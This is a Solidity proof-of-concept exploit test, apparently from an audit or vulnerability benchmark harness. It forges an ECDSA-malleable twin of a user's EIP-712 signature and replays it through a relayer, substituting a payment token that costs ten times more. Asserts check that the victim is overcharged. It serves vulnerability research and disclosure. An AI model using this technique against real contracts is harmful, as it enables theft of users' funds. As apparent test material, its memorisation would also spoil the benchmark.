// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L09_r3 is ExhibitHarness {
    MockERC20 public tokenB;

    function _setupPayments() internal {
        tokenB = new MockERC20();
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(tokenB), 1000e18);
    }

    function _malleate(bytes memory sig) internal pure returns (bytes memory) {
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        uint256 s2 = n - uint256(s);
        uint8 v2 = v == 27 ? 28 : 27;
        return abi.encodePacked(r, bytes32(s2), v2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupPayments();

        // Alice: normal user wanting a gasless agent creation paid in mockToken
        uint256 pk = 0xA11CE;
        address alice = vm.addr(pk);
        mockToken.mint(alice, 10_000e18);
        tokenB.mint(alice, 10_000e18);
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        // Alice signs the EIP-712 digest (binds projectId/proposal/serverURL only,
        // NOT the payment token) and hands it to a relayer
        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        (bytes memory sig, address signer) = generateSignature(pid, proposal, url);
        assertEq(signer, alice, "signer mismatch");

        // Derive the malleable twin signature (r, n-s, flipped v)
        bytes memory sig2 = _malleate(sig);
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        assertEq(blueprint.getSignerAddress(digest, sig2), alice, "malleable twin signer mismatch");

        // register impact watchers BEFORE funds move
        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(alice);
        _protocol(address(blueprint));
        _measureToken(address(tokenB));

        uint256 aliceTokenBBefore = tokenB.balanceOf(alice);
        uint256 aliceMockBefore = mockToken.balanceOf(alice);

        // Attacker (malicious/careless relayer) replays Alice's malleable twin but
        // substitutes tokenAddress = tokenB, whose create-agent cost is 10x higher
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(
            pid, proposal, workerAddress, url, address(tokenB), sig2
        );

        // Agent was created and Alice was charged 1000e18 of tokenB instead of 100e18 of mockToken
        assertNotEq(reqId, bytes32(0), "agent not created");
        assertEq(tokenB.balanceOf(alice), aliceTokenBBefore - 1000e18, "Alice not overcharged on tokenB");
        assertEq(mockToken.balanceOf(alice), aliceMockBefore, "intended token untouched");
        assertEq(
            tokenB.balanceOf(blueprint.feeCollectionWalletAddress()),
            1000e18,
            "fee wallet did not receive substituted-token payment"
        );

        // Explicitly declare the measured harm and broken invariant
        _impact("victim_loss_amount", 1000e18);
        _impact("broken_invariant", 1);
    }
}
